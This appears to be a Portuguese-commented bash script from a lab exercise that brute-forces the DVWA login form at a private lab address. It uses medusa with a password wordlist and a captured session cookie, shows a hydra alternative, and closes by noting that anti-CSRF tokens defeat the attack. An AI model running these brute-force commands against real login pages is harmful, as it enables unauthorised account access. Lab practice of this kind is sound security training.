#!/bin/bash
# Automação de tentativas em formulário web - DVWA
# Pré-requisito: DVWA com Security Level = Low, PHPSESSID capturado via Burp Suite ou navegador

ALVO="192.168.56.102"
SESSAO="COLE_AQUI_O_PHPSESSID_CAPTURADO"

echo "[*] Iniciando brute force no formulário de login do DVWA ($ALVO)"
medusa -h "$ALVO" -u admin -P ../wordlists/senhas.txt -M http \
  -m DIR:/dvwa/login.php \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m COOKIE:"security=low; PHPSESSID=$SESSAO"

# Alternativa com Hydra (lida melhor com sessão/cookie dinâmicos):
# hydra -l admin -P ../wordlists/senhas.txt $ALVO http-post-form \
#   "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed:H=Cookie: security=low; PHPSESSID=$SESSAO"

# Observação: em Security Level Medium/High o DVWA usa token anti-CSRF,
# o que quebra esse tipo de ataque automatizado simples (ver seção de mitigações no README).
